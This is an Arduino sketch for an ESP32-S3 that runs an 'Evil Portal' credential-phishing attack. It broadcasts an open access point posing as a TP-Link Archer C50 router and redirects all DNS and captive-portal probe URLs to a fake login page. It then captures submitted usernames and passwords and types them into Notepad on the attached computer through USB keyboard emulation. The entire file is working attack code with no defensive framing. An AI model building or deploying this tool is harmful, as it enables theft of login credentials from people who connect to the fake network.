//    Board            : ESP32S3 Dev Module
//    USB Mode         : USB-OTG (TinyUSB) 
//    USB CDC On Boot  : Enabled      
//    Flash Size       : 16MB (128Mb)   
//    Flash Mode       : QIO 80MHz   
//    PSRAM            : OPI PSRAM 
//    Partition Scheme : 16M Flash (3MB APP/9.9MB FATFS)
//    CPU Freq         : 240MHz
//    Upload Speed     : 921600

#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <esp_wifi.h>
#include "portal_html.h"

#include "USB.h"
#include "USBHIDKeyboard.h"

USBHIDKeyboard Keyboard;

const char* AP_SSID = "TP-Link_C50_7A4E";
const byte  DNS_PORT = 53;

WebServer server(80);
DNSServer dnsServer;
String espMacStr;              // "AA:BB:CC:DD:EE:FF"
bool notepadOpened = false;

void openNotepad() {
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  Keyboard.releaseAll();
  delay(1200);

  Keyboard.print("notepad");
  delay(80);
  Keyboard.write(KEY_RETURN);
  delay(2500);

  notepadOpened = true;
}

void typeLine(const String& line) {
  if (!notepadOpened) openNotepad();
  Keyboard.print(line);
  Keyboard.write(KEY_RETURN);
  delay(150);
}

void handleRoot() {
  server.send_P(200, "text/html", PORTAL_HTML);
}

void handleLogin() {
  String user = server.arg("username");
  String pass = server.arg("password");

  if (user.length() > 0) {
    String line = espMacStr + " -> user: " + user;
    Serial.println(line);
    typeLine(line);
  }
  if (pass.length() > 0) {
    String line = espMacStr + " -> pass: " + pass;
    Serial.println(line);
    typeLine(line);
  }

  const char* checking =
    "<!DOCTYPE html><html><head><meta charset='UTF-8'>"
    "<meta http-equiv='refresh' content='2;url=/'>"
    "<title>Archer C50</title>"
    "<style>body{font-family:Arial;text-align:center;padding-top:80px;color:#333}</style>"
    "</head><body><h3>Đang kiểm tra thông tin đăng nhập...</h3></body></html>";
  server.send_P(200, "text/html", checking);
}

void handleNotFound() {
  server.send_P(200, "text/html", PORTAL_HTML);
}

void setup() {
  Serial.begin(115200);
  delay(500);

  // ---- Khởi tạo USB HID TRƯỚC WiFi ----
  Keyboard.begin();
  USB.begin();
  delay(3000);  

#if defined(ARDUINO_USB_MODE) && (ARDUINO_USB_MODE == 0)
  Serial.println("USB Mode: TinyUSB (HID OK)");
#else
  Serial.println("USB Mode: HWCDC (HID se KHONG hoat dong!)");
  Serial.println("-> Doi Tools > USB Mode = USB-OTG (TinyUSB)");
#endif

  Serial.printf("Flash   : %u MB\n", ESP.getFlashChipSize() / (1024 * 1024));
  Serial.printf("PSRAM   : %u MB\n", ESP.getPsramSize()    / (1024 * 1024));
  Serial.printf("Heap    : %u bytes\n", ESP.getFreeHeap());
  Serial.printf("PSRAM fr: %u bytes\n", ESP.getFreePsram());

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID);
  delay(100);

  espMacStr = WiFi.softAPmacAddress();
  espMacStr.toUpperCase();

  Serial.print("AP MAC  : "); Serial.println(espMacStr);
  Serial.print("SSID    : "); Serial.println(AP_SSID);
  Serial.print("IP      : "); Serial.println(WiFi.softAPIP());
  Serial.println("Evil Portal ready. Waiting for creds...");

  dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());

  server.on("/", HTTP_GET,  handleRoot);
  server.on("/", HTTP_POST, handleLogin);

  server.on("/generate_204",           HTTP_GET, handleRoot);
  server.on("/gen_204",                HTTP_GET, handleRoot);
  server.on("/hotspot-detect.html",    HTTP_GET, handleRoot);
  server.on("/connecttest.txt",        HTTP_GET, handleRoot);
  server.on("/ncsi.txt",               HTTP_GET, handleRoot);
  server.on("/redirect",               HTTP_GET, handleRoot);
  server.on("/canonical.html",         HTTP_GET, handleRoot);
  server.on("/success.txt",            HTTP_GET, handleRoot);
  server.on("/fwlink",                 HTTP_GET, handleRoot);
  server.on("/library/test/success.html", HTTP_GET, handleRoot);

  server.onNotFound(handleNotFound);
  server.begin();
  Serial.println("HTTP server on :80");
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
}
